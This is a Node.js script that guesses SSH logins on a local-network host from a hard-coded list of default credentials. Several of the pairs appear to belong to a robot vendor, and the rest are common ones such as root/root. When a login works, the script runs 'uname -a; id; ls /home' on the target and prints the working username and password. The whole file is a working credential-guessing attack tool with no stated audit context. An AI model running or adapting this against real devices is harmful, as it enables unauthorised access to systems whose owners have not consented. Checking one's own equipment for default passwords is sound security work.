const { Client } = require('ssh2');
const HOST = process.argv[2] || '192.168.1.84';

const candidates = [
  ['root', '111111'],
  ['umbratek', '111111'],
  ['root', 'root'],
  ['root', 'umbratek'],
  ['umbratek', 'umbratek'],
  ['ubuntu', 'ubuntu'],
  ['root', '123456'],
  ['root', 'admin'],
  ['utra', 'utra'],
  ['robot', 'robot'],
];

function tryLogin(user, password) {
  return new Promise((resolve) => {
    const c = new Client();
    const done = (ok, info) => { try { c.end(); } catch {} resolve({ ok, info }); };
    const t = setTimeout(() => done(false, 'timeout'), 8000);
    c.on('ready', () => {
      c.exec('uname -a; id; ls /home', (err, stream) => {
        if (err) return done(true, 'ready (exec failed)');
        let out = '';
        stream.on('data', d => out += d);
        stream.on('close', () => { clearTimeout(t); done(true, out.trim()); });
      });
    });
    c.on('error', (e) => { clearTimeout(t); done(false, e.message); });
    c.connect({ host: HOST, port: 22, username: user, password, readyTimeout: 7000 });
  });
}

(async () => {
  for (const [u, p] of candidates) {
    const r = await tryLogin(u, p);
    console.log(`${u}:${p}`.padEnd(22), r.ok ? 'SUCCESS\n' + r.info : r.info);
    if (r.ok) { console.log('\n>>> credentials:', u, '/', p); process.exit(0); }
    await new Promise(r => setTimeout(r, 700));
  }
  console.log('no default credentials matched');
})();
